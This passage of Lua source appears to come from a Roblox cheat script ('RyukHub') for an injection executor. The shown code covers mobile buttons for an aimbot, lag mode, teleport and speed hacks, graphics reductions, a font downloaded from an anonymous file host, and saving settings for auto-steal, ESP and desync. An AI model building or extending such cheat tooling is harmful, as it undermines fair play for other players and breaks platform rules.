stopAutoPlay=function() State.AutoPlay.stop() end

-- ============================================================
-- MOBILE BUTTONS (unchanged)
-- ============================================================
local function loadBtnPositions()
	if not (isfile and isfile(MOB_POS_FILE)) then return {} end
	local ok, data = pcall(function() return HttpService:JSONDecode(readfile(MOB_POS_FILE)) end)
	if ok and type(data)=="table" then return data end
	return {}
end
local function saveBtnPositions()
	if not writefile or not mobGuiRef then return end
	local out = {}
	for _, child in ipairs(mobGuiRef:GetDescendants()) do
		if child:IsA("Frame") and child:GetAttribute("BtnKey") then
			local key = child:GetAttribute("BtnKey")
			out[key] = {xo=child.Position.X.Offset, yo=child.Position.Y.Offset}
		end
	end
	pcall(function() writefile(MOB_POS_FILE, HttpService:JSONEncode(out)) end)
end

destroyMobileButtons=function()
	if mobGuiRef then pcall(function() mobGuiRef:Destroy() end); mobGuiRef=nil end
	for _, name in ipairs({"RyukMobileButtons"}) do
		local old = game:GetService("CoreGui"):FindFirstChild(name)
		if old then old:Destroy() end
		local pgui = LP:FindFirstChild("PlayerGui")
		if pgui then local o = pgui:FindFirstChild(name); if o then o:Destroy() end end
	end
	mobBtnRefs = {}
end

State.setBurstMode=function(on)
	local isCarry = s2SpeedMode == 1 or s2SpeedMode == 3
	setS2SpeedMode(on and (isCarry and 3 or 2) or (isCarry and 1 or 0))
end

buildMobileButtons=function()
	destroyMobileButtons()
	if not State.mobileButtonsEnabled then return end
	local savedPositions = loadBtnPositions()
	local BTN_SIZE = math.floor((State.mobileButtonsSize or 80) * 0.55)
	local BTN_GAP = 10
	local COLS = 3
	local buttons = {
		{key="drop", label="DROP\nBR", toggle=false, exclusive=false},
		{key="autoBat", label="BAT\nAIMBOT", toggle=true, exclusive=true},
		{key="tpDown", label="TP\nDOWN", toggle=false, exclusive=false},
		{key="carrySpeed", label="CARRY\nSPD", toggle=true, exclusive=false},
		{key="lagger", label="LAGGER\nMODE", toggle=true, exclusive=false},
		{key="instaReset", label="INSTA\nRESET", toggle=false, exclusive=false},
		{key="autoRoute", label="AUTO\nROUTE", toggle=true, exclusive=false},
		{key="streamMode", label="STREAM\nMODE", toggle=true, exclusive=false},
	}
	local totalW = (COLS * (BTN_SIZE + BTN_GAP)) - BTN_GAP
	local totalH = (math.ceil(#buttons / COLS) * (BTN_SIZE + BTN_GAP)) - BTN_GAP
	local PAD = 10
	local vp = workspace.CurrentCamera and workspace.CurrentCamera.ViewportSize or Vector2.new(800,600)
	if vp.X < 200 or vp.Y < 200 then vp = Vector2.new(800,600) end
	local savedPanel = savedPositions["_panel"]
	local panelXO = savedPanel and savedPanel.xo or (vp.X - totalW - PAD * 2 - 18)
	local panelYO = savedPanel and savedPanel.yo or math.max(10, vp.Y / 2 - (totalH + PAD * 2) / 2)
	panelXO = math.clamp(panelXO, 4, math.max(4, vp.X - totalW - PAD * 2 - 4))
	panelYO = math.clamp(panelYO, 4, math.max(4, vp.Y - totalH - PAD * 2 - 4))
	local gui2 = Instance.new("ScreenGui")
	gui2.Name = "RyukMobileButtons"; gui2.ResetOnSpawn=false; gui2.DisplayOrder=100; gui2.IgnoreGuiInset=true; gui2.Enabled=true
	gui2.ZIndexBehavior=Enum.ZIndexBehavior.Global
	pcall(function() if syn and syn.protect_gui then syn.protect_gui(gui2) end end)
	local visibleParent = gui and gui.Parent
	if visibleParent then
		gui2.Parent=visibleParent
	elseif not pcall(function() gui2.Parent=game:GetService("CoreGui") end) then
		gui2.Parent=LP:WaitForChild("PlayerGui")
	end
	mobGuiRef = gui2
	local onColor = C.pink
	local offBg = C.row
	local borderOff = C.border
	local borderOn = C.lpink
	local textOff = C.white
	local textOn = C.white
	local strokeW = math.max(2, math.floor(BTN_SIZE * 0.05))
	local cornerR = State.circleButtonsEnabled and BTN_SIZE or math.max(8, math.floor(BTN_SIZE * 0.22))
	local fontSize = math.max(8, math.floor((State.mobileButtonsSize or 80) * 0.12))
	local panel = Instance.new("Frame", gui2)
	panel.Name="MobPanel"; panel.Size=UDim2.new(0,totalW+PAD*2,0,totalH+PAD*2); panel.Position=UDim2.new(0,panelXO,0,panelYO)
	panel.BackgroundTransparency=1; panel.BorderSizePixel=0; panel.Active=true; panel.ZIndex=99
	if State.perButtonDragEnabled then panel.Visible=false; panel.Active=false end
	if not State.perButtonDragEnabled and not State.mobileButtonsLocked then
		local dragStart, dragStartPos, dragging
		panel.InputBegan:Connect(function(input)
			if input.UserInputType==Enum.UserInputType.MouseButton1 or input.UserInputType==Enum.UserInputType.Touch then
				dragging=true; dragStart=input.Position; dragStartPos=panel.Position
				input.Changed:Connect(function()
					if input.UserInputState==Enum.UserInputState.End then
						dragging=false
						if writefile then
							local posData=loadBtnPositions(); posData["_panel"]={xo=panel.Position.X.Offset,yo=panel.Position.Y.Offset}
							pcall(function() writefile(MOB_POS_FILE,HttpService:JSONEncode(posData)) end)
						end
					end
				end)
			end
		end)
		State.trackConnection(UIS.InputChanged:Connect(function(input)
			if dragging and (input.UserInputType==Enum.UserInputType.MouseMovement or input.UserInputType==Enum.UserInputType.Touch) then
				local delta=input.Position-dragStart
				local nextX=math.clamp(dragStartPos.X.Offset+delta.X,4,math.max(4,vp.X-totalW-PAD*2-4))
				local nextY=math.clamp(dragStartPos.Y.Offset+delta.Y,4,math.max(4,vp.Y-totalH-PAD*2-4))
				panel.Position=UDim2.new(0,nextX,0,nextY)
			end
		end))
	end
	for i,def in ipairs(buttons) do
		local col=(i-1)%COLS
		local rowN=math.floor((i-1)/COLS)
		local localX=PAD+col*(BTN_SIZE+BTN_GAP)
		local localY=PAD+rowN*(BTN_SIZE+BTN_GAP)
		local sp=savedPositions[def.key]
		local initXO=State.perButtonDragEnabled and (sp and sp.xo or panelXO+localX) or localX
		local initYO=State.perButtonDragEnabled and (sp and sp.yo or panelYO+localY) or localY
		if State.perButtonDragEnabled then
			initXO=math.clamp(initXO,4,math.max(4,vp.X-BTN_SIZE-4))
			initYO=math.clamp(initYO,4,math.max(4,vp.Y-BTN_SIZE-4))
		end
		local frameParent=State.perButtonDragEnabled and gui2 or panel
		local frame=Instance.new("Frame",frameParent)
		frame.Name="MobBtn_"..def.key; frame.Size=UDim2.new(0,BTN_SIZE,0,BTN_SIZE); frame.Position=UDim2.new(0,initXO,0,initYO)
		frame.BackgroundColor3=offBg; frame.BorderSizePixel=0; frame.Active=true; frame.ZIndex=102; frame:SetAttribute("BtnKey",def.key)
		Instance.new("UICorner",frame).CornerRadius=State.circleButtonsEnabled and UDim.new(1,0) or UDim.new(0,cornerR)
		local stroke=Instance.new("UIStroke",frame); stroke.Color=borderOff; stroke.Thickness=strokeW
		local btn=Instance.new("TextButton",frame)
		btn.Size=UDim2.new(1,0,1,0); btn.BackgroundTransparency=1; btn.Text=def.label; btn.TextColor3=textOff
		btn.Font=Enum.Font.GothamBlack; btn.TextSize=fontSize; btn.LineHeight=1.1; btn.TextWrapped=true; btn.AutoButtonColor=false; btn.ZIndex=105
		local function setOn(v)
			frame:SetAttribute("BtnIsOn",v and true or false)
			TweenService:Create(frame,TweenInfo.new(0.12,Enum.EasingStyle.Quad),{BackgroundColor3=v and onColor or offBg}):Play()
			TweenService:Create(stroke,TweenInfo.new(0.12),{Color=v and borderOn or borderOff,Thickness=v and strokeW+1 or strokeW}):Play()
			TweenService:Create(btn,TweenInfo.new(0.12),{TextColor3=v and textOn or textOff}):Play()
		end
		mobBtnRefs[def.key]=setOn
		local function flash()
			TweenService:Create(frame,TweenInfo.new(0.06),{BackgroundColor3=C.purple}):Play()
			task.delay(0.18,function() if frame and frame.Parent then TweenService:Create(frame,TweenInfo.new(0.1),{BackgroundColor3=offBg}):Play() end end)
		end
		local dragStart2, dragStartPos2, dragMoved, dragDown
		if State.perButtonDragEnabled and not State.mobileButtonsLocked then
			btn.InputBegan:Connect(function(input)
				if input.UserInputType==Enum.UserInputType.MouseButton1 or input.UserInputType==Enum.UserInputType.Touch then
					dragMoved=false; dragDown=true; dragStart2=input.Position; dragStartPos2=frame.Position
					input.Changed:Connect(function() if input.UserInputState==Enum.UserInputState.End then dragDown=false; if dragMoved then pcall(saveBtnPositions) end end end)
				end
			end)
			btn.InputChanged:Connect(function(input)
				if dragDown and (input.UserInputType==Enum.UserInputType.MouseMovement or input.UserInputType==Enum.UserInputType.Touch) then
					local delta=input.Position-dragStart2
					if delta.Magnitude>4 then dragMoved=true end
					if dragMoved then
						local nextX=math.clamp(dragStartPos2.X.Offset+delta.X,4,math.max(4,vp.X-BTN_SIZE-4))
						local nextY=math.clamp(dragStartPos2.Y.Offset+delta.Y,4,math.max(4,vp.Y-BTN_SIZE-4))
						frame.Position=UDim2.new(0,nextX,0,nextY)
					end
				end
			end)
		end
		btn.Activated:Connect(function()
			if dragMoved then return end
			if def.key=="tpDown" then doTpDown(); flash(); return end
			if def.key=="drop" then if not State.dropEnabled then runDropBrainrot() end; flash(); return end
			if def.key=="guiHide" then toggleGuiVis(); flash(); return end
			if def.key=="streamMode" then
				if _G.RyukToggleStreamMode then _G.RyukToggleStreamMode() else _G.RyukStreamMode = not _G.RyukStreamMode end
				if setOn then setOn(_G.RyukStreamMode) end
				return
			end
			if def.key=="autoRoute" then
				if State.AutoRoute then State.AutoRoute.toggle(); if setOn then setOn(State.AutoRoute.isRunning()) end end
				return
			end
			if def.key=="instaReset" then
				doInstaReset()
				flash()
				return
			end
			if def.exclusive then
				local alreadyOn=(def.key=="autoPlay" and State.autoPlayEnabled) or (def.key=="autoBat" and State.autoBatToggled)
				if alreadyOn then
					if def.key=="autoPlay" then State.autoPlayEnabled=false; stopAutoPlay(); if setAutoPlay then setAutoPlay(false) end; setOn(false)
					elseif def.key=="autoBat" then stopBatAimbot(); if setAutoBat then setAutoBat(false) end; setOn(false) end
					return
				end
				if State.autoPlayEnabled and def.key~="autoPlay" then State.autoPlayEnabled=false; stopAutoPlay(); if setAutoPlay then setAutoPlay(false) end; if mobBtnRefs.autoPlay then mobBtnRefs.autoPlay(false) end end
				if State.autoBatToggled and def.key~="autoBat" then stopBatAimbot(); if setAutoBat then setAutoBat(false) end; if mobBtnRefs.autoBat then mobBtnRefs.autoBat(false) end end
				if def.key=="autoPlay" then State.autoPlayEnabled=true; startAutoPlay(); if setAutoPlay then setAutoPlay(true) end; setOn(true)
				elseif def.key=="autoBat" then startBatAimbot(); if setAutoBat then setAutoBat(true) end; setOn(true) end
				return
			end
			if def.key=="carrySpeed" then cycleS2SpeedMode(); if setOn then setOn(State.speedToggled) end; return end
			if def.key=="lagger" then State.setBurstMode(not State.burstActive); if setOn then setOn(State.burstActive) end; return end
			if def.key=="batDesync" then State.desyncBatToggled=not State.desyncBatToggled; if setDesyncBat then setDesyncBat(State.desyncBatToggled) end; setDesyncBatEnabled(State.desyncBatToggled); setOn(State.desyncBatToggled); return end
			if def.key=="antiDesync" then State.antiDesyncToggled=not State.antiDesyncToggled; if setAntiDesync then setAntiDesync(State.antiDesyncToggled) end; if State.antiDesyncToggled then startAntiDesync() else stopAntiDesync() end; setOn(State.antiDesyncToggled); return end
		end)
	end
	if mobBtnRefs.autoPlay then mobBtnRefs.autoPlay(State.autoPlayEnabled) end
	if mobBtnRefs.autoBat then mobBtnRefs.autoBat(State.autoBatToggled) end
	if mobBtnRefs.batDesync then mobBtnRefs.batDesync(State.desyncBatToggled) end
	if mobBtnRefs.antiDesync then mobBtnRefs.antiDesync(State.antiDesyncToggled) end
	if mobBtnRefs.carrySpeed then mobBtnRefs.carrySpeed(State.speedToggled) end
	if mobBtnRefs.autoRoute and State.AutoRoute then mobBtnRefs.autoRoute(State.AutoRoute.isRunning()) end
	if mobBtnRefs.lagger then mobBtnRefs.lagger(State.burstActive) end
	if mobBtnRefs.streamMode then mobBtnRefs.streamMode(_G.RyukStreamMode == true) end
end

applyFPSBoost=function()
	pcall(function() setfpscap(999999999) end)
	State.fpsBoostEnabled = true
	if not antiLagSavedLighting then
		antiLagSavedLighting = {
			Brightness = Lighting.Brightness,
			ClockTime = Lighting.ClockTime,
			OutdoorAmbient = Lighting.OutdoorAmbient,
			GlobalShadows = Lighting.GlobalShadows,
			ExposureCompensation = Lighting.ExposureCompensation,
		}
	end
	local function applyAntiLagDerender(obj)
		pcall(function()
			if obj:IsA("Accessory") or obj:IsA("Hat") then
				obj:Destroy()
			elseif obj:IsA("BasePart") then
				obj.Material = Enum.Material.Plastic
				obj.Reflectance = 0
				obj.CastShadow = false
			elseif obj:IsA("Decal") or obj:IsA("Texture") then
				obj.Transparency = 1
			elseif obj:IsA("ParticleEmitter") or obj:IsA("Trail") or obj:IsA("Beam") or obj:IsA("Fire") or obj:IsA("Smoke") or obj:IsA("Sparkles") then
				obj.Enabled = false
			end
		end)
	end
	Lighting.GlobalShadows = false
	Lighting.FogEnd = 1e10
	Lighting.Brightness = 1
	Lighting.EnvironmentDiffuseScale = 0
	Lighting.EnvironmentSpecularScale = 0
	for _, e in pairs(Lighting:GetChildren()) do
		pcall(function()
			if e:IsA("BlurEffect") or e:IsA("SunRaysEffect") or e:IsA("ColorCorrectionEffect") or e:IsA("BloomEffect") or e:IsA("DepthOfFieldEffect") then
				e.Enabled = false
			end
		end)
	end
	for _, obj in ipairs(workspace:GetDescendants()) do applyAntiLagDerender(obj) end
	if Conns.antiLagDesc then Conns.antiLagDesc:Disconnect(); Conns.antiLagDesc = nil end
	Conns.antiLagDesc = workspace.DescendantAdded:Connect(function(obj)
		if State.fpsBoostEnabled then applyAntiLagDerender(obj) end
	end)
end

disableAntiLag=function()
	State.fpsBoostEnabled = false
	if Conns.antiLagDesc then Conns.antiLagDesc:Disconnect(); Conns.antiLagDesc = nil end
	pcall(function()
		if antiLagSavedLighting then
			Lighting.Brightness = antiLagSavedLighting.Brightness
			Lighting.ClockTime = antiLagSavedLighting.ClockTime
			Lighting.OutdoorAmbient = antiLagSavedLighting.OutdoorAmbient
			Lighting.GlobalShadows = antiLagSavedLighting.GlobalShadows
			Lighting.ExposureCompensation = antiLagSavedLighting.ExposureCompensation or 0
		end
	end)
end

local advancedFpsLighting = nil

local function disableFpsOptimizerAnimations()
	State.animEnabled = false
	State.rembembiAnimEnabled = false
	State.zombieModeEnabled = false
	State.toyAnimEnabled = false
	State.unwalkEnabled = false
	if setAnimToggle then setAnimToggle(false) end
	if setRembembiToggle then setRembembiToggle(false) end
	if setZombieToggle then setZombieToggle(false) end
	if setToyAnim then setToyAnim(false) end
	if setUnwalkToggle then setUnwalkToggle(false) end
	if applyAnimationPack then applyAnimationPack("OFF") end
end

local function optimizeAdvancedFpsObject(obj)
	pcall(function()
		if obj:IsA("ParticleEmitter") or obj:IsA("Trail") or obj:IsA("Beam")
			or obj:IsA("Fire") or obj:IsA("Smoke") or obj:IsA("Sparkles")
			or obj:IsA("PointLight") or obj:IsA("SpotLight") or obj:IsA("SurfaceLight") then
			obj.Enabled = false
		elseif obj:IsA("Decal") or obj:IsA("Texture") then
			obj.Transparency = 1
		elseif obj:IsA("SpecialMesh") then
			obj.TextureId = ""
		elseif obj:IsA("BasePart") then
			obj.CastShadow = false
			obj.Material = Enum.Material.Plastic
			obj.MaterialVariant = ""
			obj.Reflectance = 0
			if obj:IsA("MeshPart") then obj.TextureID = "" end
		elseif obj:IsA("Animator") then
			for _, track in ipairs(obj:GetPlayingAnimationTracks()) do track:Stop(0) end
		end
	end)
end

enableAdvancedFpsOptimizer=function()
	State.advancedFpsOptimizerEnabled = true
	disableFpsOptimizerAnimations()
	pcall(function() setfpscap(240) end)
	if not advancedFpsLighting then
		advancedFpsLighting = {
			Brightness = Lighting.Brightness,
			FogEnd = Lighting.FogEnd,
			FogStart = Lighting.FogStart,
			GlobalShadows = Lighting.GlobalShadows,
			EnvironmentDiffuseScale = Lighting.EnvironmentDiffuseScale,
			EnvironmentSpecularScale = Lighting.EnvironmentSpecularScale,
		}
	end
	pcall(function()
		Lighting.GlobalShadows = false
		Lighting.FogEnd = 1e10
		Lighting.FogStart = 1e10
		Lighting.EnvironmentDiffuseScale = 0
		Lighting.EnvironmentSpecularScale = 0
		local terrain = workspace:FindFirstChildOfClass("Terrain")
		if terrain then
			terrain.Decoration = false
			terrain.WaterWaveSize = 0
			terrain.WaterWaveSpeed = 0
			terrain.WaterReflectance = 0
			terrain.WaterTransparency = 1
		end
		for _, effect in ipairs(Lighting:GetChildren()) do
			if effect:IsA("PostEffect") then effect.Enabled = false
			elseif effect:IsA("Atmosphere") then effect.Density = 0
			elseif effect:IsA("Clouds") then effect.Cover = 0; effect.Density = 0 end
		end
	end)
	task.spawn(function()
		for index, obj in ipairs(workspace:GetDescendants()) do
			if not State.advancedFpsOptimizerEnabled then return end
			optimizeAdvancedFpsObject(obj)
			if index % 100 == 0 then RunService.Heartbeat:Wait() end
		end
	end)
	if Conns.advancedFpsDesc then Conns.advancedFpsDesc:Disconnect() end
	Conns.advancedFpsDesc = workspace.DescendantAdded:Connect(function(obj)
		if State.advancedFpsOptimizerEnabled then optimizeAdvancedFpsObject(obj) end
	end)
end

disableAdvancedFpsOptimizer=function()
	State.advancedFpsOptimizerEnabled = false
	if Conns.advancedFpsDesc then Conns.advancedFpsDesc:Disconnect(); Conns.advancedFpsDesc = nil end
	pcall(function()
		if advancedFpsLighting then
			Lighting.Brightness = advancedFpsLighting.Brightness
			Lighting.FogEnd = advancedFpsLighting.FogEnd
			Lighting.FogStart = advancedFpsLighting.FogStart
			Lighting.GlobalShadows = advancedFpsLighting.GlobalShadows
			Lighting.EnvironmentDiffuseScale = advancedFpsLighting.EnvironmentDiffuseScale
			Lighting.EnvironmentSpecularScale = advancedFpsLighting.EnvironmentSpecularScale
		end
	end)
end

enableUltraMode=function()
	State.ultraModeEnabled = true
	if not State.fpsBoostEnabled then
		pcall(applyFPSBoost)
	end
	pcall(function()
		Lighting.GlobalShadows = false
		Lighting.FogEnd = 1e10
		Lighting.Brightness = 1
		Lighting.EnvironmentDiffuseScale = 0
		Lighting.EnvironmentSpecularScale = 0
		local terrain = workspace:FindFirstChildOfClass("Terrain")
		if terrain then
			terrain.WaterWaveSize = 0
			terrain.WaterWaveSpeed = 0
			terrain.WaterReflectance = 0
			terrain.WaterTransparency = 1
			terrain.Decoration = false
		end
	end)
	for _,obj in ipairs(workspace:GetDescendants()) do
		pcall(function()
			if obj:IsA("BasePart") then
				obj.Material = Enum.Material.SmoothPlastic
				obj.Reflectance = 0
				obj.CastShadow = false
			elseif obj:IsA("ParticleEmitter") or obj:IsA("Trail") or obj:IsA("Beam") or obj:IsA("Smoke") or obj:IsA("Fire") or obj:IsA("Sparkles") then
				obj.Enabled = false
			elseif obj:IsA("PointLight") or obj:IsA("SpotLight") or obj:IsA("SurfaceLight") then
				obj.Enabled = false
			elseif obj:IsA("Decal") or obj:IsA("Texture") then
				obj.Transparency = 1
			end
		end)
	end
end

disableUltraMode=function()
	State.ultraModeEnabled = false
end

State.CustomFont={face=nil,badFace=nil,conn=nil,original={}}

State.CustomFont.shouldSkip=function(obj)
	if obj:IsA("TextLabel") or obj:IsA("TextButton") or obj:IsA("TextBox") then
		if obj.TextStrokeTransparency ~= 1 then return false end
		local cur = tostring(obj.FontFace)
		return cur == State.CustomFont.badFace or string.find(cur, "BuilderIcons") ~= nil
	end
	return true
end

State.CustomFont.apply=function(obj)
	if (obj:IsA("TextLabel") or obj:IsA("TextButton") or obj:IsA("TextBox")) and not State.CustomFont.shouldSkip(obj) then
		if not State.CustomFont.original[obj] then State.CustomFont.original[obj] = obj.FontFace end
		pcall(function() obj.FontFace = State.CustomFont.face end)
	end
end

State.CustomFont.setup=function()
	if State.CustomFont.face then return true end
	local ok = pcall(function()
		if isfile and writefile and getcustomasset then
			if not isfile("v4mp_starborn.ttf") then
				writefile("v4mp_starborn.ttf", game:HttpGet("https://granny.anondrop.net/uploads/6c2505542959f371/Starborn.ttf"))
			end
			writefile("v4mp_starborn.json", HttpService:JSONEncode({
				name = "Starborn",
				faces = {{name="Regular",weight=400,style="normal",assetId=getcustomasset("v4mp_starborn.ttf")}}
			}))
			State.CustomFont.face = Font.new(getcustomasset("v4mp_starborn.json"))
			State.CustomFont.badFace = tostring(Font.new("rbxasset://LuaPackages/Packages/_Index/BuilderIcons/BuilderIcons/BuilderIcons.json"))
		end
	end)
	return ok and State.CustomFont.face ~= nil
end

enableCustomFont=function()
	if State.customFontEnabled then return end
	if not State.CustomFont.setup() then return end
	State.customFontEnabled = true
	for _,obj in pairs(game:GetDescendants()) do State.CustomFont.apply(obj) end
	if State.CustomFont.conn then State.CustomFont.conn:Disconnect(); State.CustomFont.conn=nil end
	State.CustomFont.conn = game.DescendantAdded:Connect(function(obj)
		if State.customFontEnabled then State.CustomFont.apply(obj) end
	end)
end

disableCustomFont=function()
	State.customFontEnabled = false
	if State.CustomFont.conn then State.CustomFont.conn:Disconnect(); State.CustomFont.conn = nil end
	for obj,orig in pairs(State.CustomFont.original) do
		pcall(function()
			if obj and obj.Parent then obj.FontFace = orig end
		end)
	end
	State.CustomFont.original = {}
end

saveConfig=function(silent)
	local cfg={
		normalSpeed=State.normalSpeed, carrySpeed=State.carrySpeed,
		autoSwitchSpeed=State.autoSwitchSpeedEnabled,
		autoBatKey=Keys.autoBat.Name, desyncBatKey=Keys.desyncBat.Name, desyncBatMode=State.desyncBatMode, antiDesyncKey=Keys.antiDesync.Name, speedKey=Keys.speed.Name,
		autoStealEnabled=Steal.AutoStealEnabled, grabRadius=Steal.StealRadius,
		delayRadius=Steal.DelayRadius, stopTime=Steal.StopTime, stopEnabled=Steal.StopEnabled,
		infJump=State.infJumpEnabled, infJumpMode=State.infJumpMode,
		antiRagdoll=State.antiRagdollEnabled, antiRagdollMode=State.antiRagdollMode, fpsBoost=State.fpsBoostEnabled, advancedFpsOptimizer=State.advancedFpsOptimizerEnabled,
		medusaCounter=State.medusaCounterEnabled, batCounter=State.batCounterEnabled,
		espEnabled=State.espEnabled, tracerEnabled=State.tracerEnabled, autoTPEnabled=State.autoTPEnabled, autoTPHeight=State.autoTPHeight,
		mobileButtonsEnabled=State.mobileButtonsEnabled, mobileButtonsSize=State.mobileButtonsSize,
		circleButtonsEnabled=State.circleButtonsEnabled, perButtonDragEnabled=State.perButtonDragEnabled, mobileButtonsLocked=State.mobileButtonsLocked,
		controllerBinds=State.Controller.configSnapshot(),
		dropBrainrotKey=Keys.dropBrainrot.Name,
		autoPlayKey=Keys.autoPlay.Name, autoPlaySide=State.autoPlaySide, autoPlayMode=State.autoPlayMode,
		autoPlayAutoToggle=State.autoPlayAutoToggle, autoPlayWaypointESP=State.autoPlayWaypointESP,
		autoPlayCooldown=State.AutoPlay.cooldown, autoPlayOffsets=State.AutoPlay.offsets,
		guiHideKey=Keys.guiHide.Name,
		bodyLockEnabled=State.bodyLockEnabled,
		bodyLockRange=State.bodyLockRange,
		animEnabled=State.animEnabled, rembembiAnimEnabled=State.rembembiAnimEnabled, zombieModeEnabled=State.zombieModeEnabled, unwalkEnabled=State.unwalkEnabled,
		tpDownKey=Keys.tpDown.Name,
		burstNormalSpeed=State.burstNormalSpeed, burstCarrySpeed=State.burstCarrySpeed,
		burstKey=Keys.burst.Name,
		autoBatSpeed=State.autoBatSpeed,
		aimbotMode=State.aimbotMode,
		stealDuration=Steal.StealDuration,
		desyncBatEnabled=State.desyncBatToggled,
		antiDesyncEnabled=State.antiDesyncToggled,
		stretchRez=State.stretchRezEnabled, stretchFOV=State.stretchFOV, normalFOV=State.normalFOV,
		darkMode=State.darkModeEnabled,
		ultraMode=State.ultraModeEnabled,
		customFontEnabled=State.customFontEnabled,
		skyTheme=State.skyTheme,
		headlessEnabled=State.headlessEnabled,
		greenHornsEnabled=State.greenHornsEnabled,
		korbloxEnabled=State.korbloxEnabled,
		toyAnimEnabled=State.toyAnimEnabled,
		ragdollCountdownEnabled=State.ragdollCountdownEnabled,
		stealMode=Steal.mode,
		semiRadius=Steal.semiRadius,
		showFlyButton=State.showFlyButton,
		showDesyncButton=State.showDesyncButton,
		antiDieEnabled=State.antiDieEnabled,
		selectedAnimationPack=selectedAnimationPack,
		instaResetKey=Keys.instaReset.Name,
	}
	local ok=pcall(function() if writefile then writefile("RyukHubConfig.json",HttpService:JSONEncode(cfg)) else error("no writefile") end end)
	if silent then return ok end
	if ok then
		local prev=UI.saveBtn.Text; UI.saveBtn.Text="✓ Saved! ✓"; task.wait(1.5); UI.saveBtn.Text=prev
	else UI.saveBtn.Text="✗ Failed!"; task.wait(1.5); UI.saveBtn.Text="✓  Save Config  ✓" end
end

loadConfig=function()
	local hasFile=false
	pcall(function()
		if isfile then hasFile=isfile("RyukHubConfig.json")
		elseif readfile then pcall(function() readfile("RyukHubConfig.json"); hasFile=true end) end
	end)
	if not hasFile then return end
	local ok,cfg=pcall(function() return HttpService:JSONDecode(readfile("RyukHubConfig.json")) end)
	if not ok or not cfg then return end
	if cfg.normalSpeed and type(cfg.normalSpeed)=="number" then State.normalSpeed=cfg.normalSpeed; UI.normalBox.Text=tostring(cfg.normalSpeed) end
	if cfg.carrySpeed  and type(cfg.carrySpeed)=="number"  then State.carrySpeed=cfg.carrySpeed;   UI.carryBox.Text=tostring(cfg.carrySpeed)   end
	if cfg.autoSwitchSpeed~=nil then
		State.autoSwitchSpeedEnabled=cfg.autoSwitchSpeed==true
		if State.setAutoSwitchSpeed then State.setAutoSwitchSpeed(State.autoSwitchSpeedEnabled) end
		State._autoSwitchWasSteal=nil
		if State.autoSwitchSpeedEnabled then task.defer(State.updateAutoSwitchSpeed) end
	end
	if cfg.autoBatKey  and Enum.KeyCode[cfg.autoBatKey]    then Keys.autoBat=Enum.KeyCode[cfg.autoBatKey]; if autoBatKeyBtn then autoBatKeyBtn.Text=State.Controller.displayName(Keys.autoBat) end end
	if cfg.desyncBatKey and Enum.KeyCode[cfg.desyncBatKey] then Keys.desyncBat=Enum.KeyCode[cfg.desyncBatKey]; if State.desyncBatKeyBtn then State.desyncBatKeyBtn.Text=State.Controller.displayName(Keys.desyncBat) end end
	if cfg.desyncBatMode=="V1" or cfg.desyncBatMode=="V2" then
		State.desyncBatMode=cfg.desyncBatMode
		for _, button in ipairs(State.desyncBatKeyBtn.Parent:GetChildren()) do
			if button.Name=="DesyncModeButton" then button.BackgroundColor3=button.Text==State.desyncBatMode and C.on or C.ink end
		end
	end
	if cfg.antiDesyncKey and Enum.KeyCode[cfg.antiDesyncKey] then Keys.antiDesync=Enum.KeyCode[cfg.antiDesyncKey]; if antiDesyncKeyBtn then antiDesyncKeyBtn.Text=State.Controller.displayName(Keys.antiDesync) end end
	if cfg.speedKey    and Enum.KeyCode[cfg.speedKey]      then Keys.speed=Enum.KeyCode[cfg.speedKey]; if speedKeyBtn then speedKeyBtn.Text=State.Controller.displayName(Keys.speed) end end
	if cfg.autoPlayKey and Enum.KeyCode[cfg.autoPlayKey]   then Keys.autoPlay=Enum.KeyCode[cfg.autoPlayKey]; if autoPlayKeyBtn then autoPlayKeyBtn.Text=State.Controller.displayName(Keys.autoPlay) end end
	if cfg.instaResetKey and Enum.KeyCode[cfg.instaResetKey] then
		Keys.instaReset = Enum.KeyCode[cfg.instaResetKey]
		if instaResetKeyBtn then instaResetKeyBtn.Text = State.Controller.displayName(Keys.instaReset) end
	end
	if type(cfg.controllerBinds)=="table" then
		for action,keyName in pairs(cfg.controllerBinds) do
			local keyCode=type(keyName)=="string" and Enum.KeyCode[keyName] or nil
			if State.Controller.keys[action] and keyCode and (keyCode==Enum.KeyCode.Unknown or State.Controller.isButtonKeyCode(keyCode)) then
				State.Controller.keys[action]=keyCode
				if State.Controller.keyBtns[action] then State.Controller.keyBtns[action].Text=State.Controller.displayName(keyCode) end
			end
		end
	end
	if cfg.autoPlaySide=="right" or cfg.autoPlaySide=="left" or cfg.autoPlaySide=="Auto" or cfg.autoPlaySide=="Left" or cfg.autoPlaySide=="Right" then
		State.autoPlaySide=cfg.autoPlaySide=="right" and "Right" or cfg.autoPlaySide=="left" and "Left" or cfg.autoPlaySide
		if autoPlaySideBtn then autoPlaySideBtn.Text="Side: "..State.autoPlaySide end
	end
	if cfg.autoPlayMode=="Full" or cfg.autoPlayMode=="Half" or cfg.autoPlayMode=="Semi" then
		State.autoPlayMode=cfg.autoPlayMode
		if State.AutoPlay.modeBtn then State.AutoPlay.modeBtn.Text="Mode: "..State.autoPlayMode end
	end
	if cfg.autoPlayAutoToggle~=nil then
		State.autoPlayAutoToggle=cfg.autoPlayAutoToggle==true
		if State.AutoPlay.setAutoToggle then State.AutoPlay.setAutoToggle(State.autoPlayAutoToggle) end
	end
	if cfg.autoPlayWaypointESP~=nil then
		State.autoPlayWaypointESP=cfg.autoPlayWaypointESP==true
		if State.AutoPlay.setWaypointVisual then State.AutoPlay.setWaypointVisual(State.autoPlayWaypointESP) end
	end
	if type(cfg.autoPlayCooldown)=="number" then
		State.AutoPlay.cooldown=math.clamp(cfg.autoPlayCooldown,0,10)
		if State.AutoPlay.cooldownBox then State.AutoPlay.cooldownBox.Text=tostring(State.AutoPlay.cooldown) end
	end
	if type(cfg.autoPlayOffsets)=="table" then
		for _,pointName in ipairs({"Point1","Point2","Point3","Point4","Point5"}) do
			local saved=cfg.autoPlayOffsets[pointName]
			if type(saved)=="table" then
				if type(saved.x)=="number" then State.AutoPlay.offsets[pointName].x=saved.x end
				if type(saved.z)=="number" then State.AutoPlay.offsets[pointName].z=saved.z end
				local boxes=State.AutoPlay.pointBoxes and State.AutoPlay.pointBoxes[pointName]
				if boxes then boxes.x.Text=tostring(State.AutoPlay.offsets[pointName].x); boxes.z.Text=tostring(State.AutoPlay.offsets[pointName].z) end
			end
		end
	end
	if State.autoPlayWaypointESP and State.AutoPlay.updateWaypointESP then State.AutoPlay.updateWaypointESP() end
	if cfg.grabRadius and type(cfg.grabRadius)=="number" then
